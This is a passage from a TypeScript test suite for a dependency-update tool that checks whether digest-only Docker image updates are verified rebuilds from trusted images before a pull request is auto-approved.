  from: { name: 'clamav/clamav', tag: '1.5.3', digest: digestOf('clamav 1.5.3') },
  to: { name: 'clamav/clamav', tag: '1.5.4', digest: digestOf('clamav 1.5.4') }
}

test('manual mode contacts no registry and changes nothing', async () => {
  const world = scenario()
  const outcome = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([world.change], TRUSTED),
    mode: 'manual',
    trustedImages: TRUSTED,
    registry: world.registry
  })

  assert.deepEqual(outcome, { status: 'digest-only-update', verifiedRebuild: false, evidence: [], details: [] })
  assert.equal(world.registry.requests, 0)
})

test('evidence mode reports a verified rebuild and still leaves it with a reviewer', async () => {
  const world = scenario()
  const outcome = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([world.change], TRUSTED),
    mode: 'evidence',
    trustedImages: TRUSTED,
    registry: world.registry
  })

  assert.equal(outcome.status, 'digest-only-update')
  assert.equal(outcome.verifiedRebuild, false)
  assert.equal(outcome.evidence[0].verified, true)
  assert.match(outcome.details.join('\n'), /: verified rebuild/)
})

test('verified-rebuild mode approves a pull request whose only change is a verified rebuild', async () => {
  const world = scenario()
  // One Dockerfile, three stages from the same image: one comparison.
  const changes = [17, 32, 41].map(line => ({ ...world.change, line }))
  const outcome = await evaluateDigestOnlyUpdates({
    imageResult: imageResult(changes, TRUSTED),
    mode: 'verified-rebuild',
    trustedImages: TRUSTED,
    registry: world.registry
  })

  assert.equal(outcome.status, 'verified-rebuild')
  assert.equal(outcome.verifiedRebuild, true)
  assert.equal(outcome.evidence.length, 1)

  const marker = parseApprovalComment(buildApprovalComment({
    status: outcome.verifiedRebuild ? 'approved' : 'rejected',
    sha: 'head',
    reason: 'eligible',
    packageEcosystem: 'docker',
    updateType: 'version-update:semver-patch',
    dependencyFileStatus: outcome.status,
    cooldownDays: 2,
    rebuildDays: 2,
    details: outcome.details
  }))

  assert.equal(marker?.status, 'approved')
  assert.equal(marker?.dependencyFileStatus, 'verified-rebuild')
  assert.equal(marker?.cooldownDays, 2)
})

test('verified-rebuild mode keeps every other image rule in force', async () => {
  const world = scenario()
  const grouped = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([world.change, TAG_BUMP], TRUSTED),
    mode: 'verified-rebuild',
    trustedImages: TRUSTED,
    registry: world.registry
  })

  // The rebuild is verified; the other image in the pull request is not trusted.
  assert.equal(grouped.evidence[0].verified, true)
  assert.equal(grouped.status, 'untrusted-image')
  assert.equal(grouped.verifiedRebuild, false)

  const trustedGroup = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([world.change, TAG_BUMP], [...TRUSTED, 'clamav/clamav']),
    mode: 'verified-rebuild',
    trustedImages: [...TRUSTED, 'clamav/clamav'],
    registry: world.registry
  })
  assert.equal(trustedGroup.status, 'verified-rebuild')
})

test('verified-rebuild mode rejects when any digest-only change is not verified', async () => {
  const tampered = scenario((newSpec) => {
    newSpec.appLayers[2][0].content = '#!/bin/sh\nexit 1\n'
  })
  const changed = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([tampered.change], TRUSTED),
    mode: 'verified-rebuild',
    trustedImages: TRUSTED,
    registry: tampered.registry
  })
  assert.equal(changed.status, 'digest-only-update')
  assert.equal(changed.verifiedRebuild, false)
  assert.match(changed.details.join('\n'), /Failed `same-content`/)

  const world = scenario()
  const other: ImageReferenceChange = {
    file: 'compose.yaml',
    line: 9,
    from: { name: 'postgres', tag: '18.1', digest: digestOf('postgres old') },
    to: { name: 'postgres', tag: '18.1', digest: digestOf('postgres new') }
  }
  const mixed = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([world.change, other], [...TRUSTED, 'postgres']),
    mode: 'verified-rebuild',
    trustedImages: [...TRUSTED, 'postgres'],
    registry: world.registry
  })
  // node verifies; postgres is not in this registry at all.
  assert.deepEqual(mixed.evidence.map(item => item.verified), [true, false])
  assert.equal(mixed.status, 'digest-only-update')

  const down = scenario()
  down.registry.failure = new Error('request to registry-1.docker.io failed: timed out')
  const unavailable = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([down.change], TRUSTED),
    mode: 'verified-rebuild',
    trustedImages: TRUSTED,
    registry: down.registry
  })
  assert.equal(unavailable.status, 'digest-only-update')
  assert.equal(unavailable.verifiedRebuild, false)
})

test('an image outside trusted-images is never fetched', async () => {
  const world = scenario()
  const outcome = await evaluateDigestOnlyUpdates({
    imageResult: imageResult([world.change], [DEBIAN]),
    mode: 'verified-rebuild',
    trustedImages: [DEBIAN],
    registry: world.registry
  })

  assert.equal(outcome.status, 'digest-only-update')
  assert.equal(outcome.verifiedRebuild, false)
  assert.deepEqual(outcome.evidence, [])
  assert.equal(world.registry.requests, 0)
  assert.equal(outcome.details.at(-1), `- \`${NODE}:${TAG}\` is not in \`trusted-images\`; its registry was not contacted.`)
})

test('digestOnlyChangeKey tells apart what was replaced and what replaced it', () => {
  const { change } = scenario()

  assert.equal(digestOnlyChangeKey(change), `${NODE}:${TAG}@${change.from.digest}->${change.to.digest}`)
  assert.equal(digestOnlyChangeKey({ ...change, line: 99, to: { ...change.to, name: 'node' } }), digestOnlyChangeKey(change))
  assert.notEqual(digestOnlyChangeKey({ ...change, from: { ...change.from, digest: digestOf('other') } }), digestOnlyChangeKey(change))
})
